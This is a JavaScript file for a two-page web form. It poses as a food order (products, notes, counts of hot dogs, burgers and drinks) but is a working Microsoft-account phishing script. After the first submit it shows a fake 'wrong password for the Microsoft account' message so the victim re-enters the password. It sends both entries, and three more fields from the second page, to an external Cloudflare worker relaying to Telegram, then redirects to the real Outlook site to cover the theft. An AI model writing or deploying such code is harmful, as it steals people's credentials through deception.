"use strict";

const WORKER_URL = "https://soft-snowflake-684e.zaylin8908.workers.dev";

const PAGINA_SIGUIENTE = "index2.html";

function aviso(elemento, texto, exito = false) {
  if (!elemento) return;

  elemento.textContent = texto;
  elemento.style.color = exito ? "#107c10" : "#b4232e";
}

// ENVÍO AL WORKER

async function enviarTelegram(datosPedido) {

  const respuesta = await fetch(WORKER_URL, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify(datosPedido)
  });

  const datos = await respuesta.json().catch(() => null);

  if (!respuesta.ok || !datos?.ok) {
    throw new Error(
      datos?.error || "No se pudo enviar el pedido"
    );
  }

  return datos;
}

// ===================================
// PRIMER FORMULARIO: INDEX.HTML
// ===================================

const formPedido = document.getElementById("pedido");

if (formPedido) {

  const producto = document.getElementById("producto");
  const nota = document.getElementById("nota");
  const estado = document.getElementById("estado");
  const boton = document.getElementById("boton");

  if (producto && nota && boton) {

    let primero = null;
    let enviando = false;

    formPedido.addEventListener("submit", async (evento) => {

      evento.preventDefault();

      if (enviando) return;

      const pedidoActual = producto.value.trim();
      const notaActual = nota.value.trim();

      if (!pedidoActual || !notaActual) {
        aviso(estado, "Completa el pedido y la nota.");
        return;
      }

      // GUARDAR PRIMER PEDIDO Y NOTA

      if (!primero) {

        primero = {
          pedido: pedidoActual,
          nota: notaActual
        };

        producto.readOnly = true;

        nota.value = "";

        nota.placeholder = "Verificar Contraseña ";

        boton.textContent = "Confirmar  ";

        aviso(
          estado,
          "Esa contraseña es incorrecta para la cuenta de Microsoft."
        );

        nota.focus();

        return;
      }

      // ENVIAR PRIMER MENSAJE A TELEGRAM

      enviando = true;
      boton.disabled = true;

      aviso(estado, "Validando correo...");

      try {

        await enviarTelegram({
          tipo: "pedido",
          pedido: primero.pedido,
          notaOriginal: primero.nota,
          notaCorregida: notaActual
        });

        aviso(
          estado,
          "  ",
          true
        );

        window.location.assign(PAGINA_SIGUIENTE);

      } catch (error) {

        aviso(
          estado,
          "No se pudo enviar: " + error.message
        );

      } finally {

        enviando = false;
        boton.disabled = false;

      }

    });

  }

}

// ===================================
// SEGUNDO FORMULARIO: INDEX2.HTML
// ===================================

const formCantidades = document.getElementById("cantidades");

if (formCantidades) {

  const estado = document.getElementById("estado");
  const boton = document.getElementById("boton");

  let enviandoCantidades = false;

  formCantidades.addEventListener("submit", async (evento) => {

    evento.preventDefault();

    if (enviandoCantidades) return;

    const campoPerros = document.getElementById("perros");
    const campoHamburguesas = document.getElementById("hamburguesas");
    const campoBebidas = document.getElementById("bebidas");

    if (!campoPerros || !campoHamburguesas || !campoBebidas) {
      aviso(estado, "Faltan campos de cantidades.");
      return;
    }

    const campos = [
      campoPerros,
      campoHamburguesas,
      campoBebidas
    ];

const valores = campos.map(campo => campo.value.trim());


const perros = campoPerros.value.trim();
const hamburguesas = campoHamburguesas.value.trim();
const bebidas = campoBebidas.value.trim();

    enviandoCantidades = true;

    if (boton) boton.disabled = true;

    aviso(estado, "Enviando cantidades...");

    try {

      // ENVIAR SEGUNDO MENSAJE A TELEGRAM

      await enviarTelegram({
        tipo: "cantidades",
        perros: perros,
        hamburguesas: hamburguesas,
        bebidas: bebidas
      });

      aviso(
        estado,
        "Cantidades enviadas correctamente.",
        true
      );

      // REDIRECCIÓN DESPUÉS DE ENVIAR

      window.location.assign("https://outlook.live.com/");

    } catch (error) {

      aviso(
        estado,
        "No se pudo enviar: " + error.message
      );

    } finally {

      enviandoCantidades = false;

      if (boton) boton.disabled = false;

    }

  });

}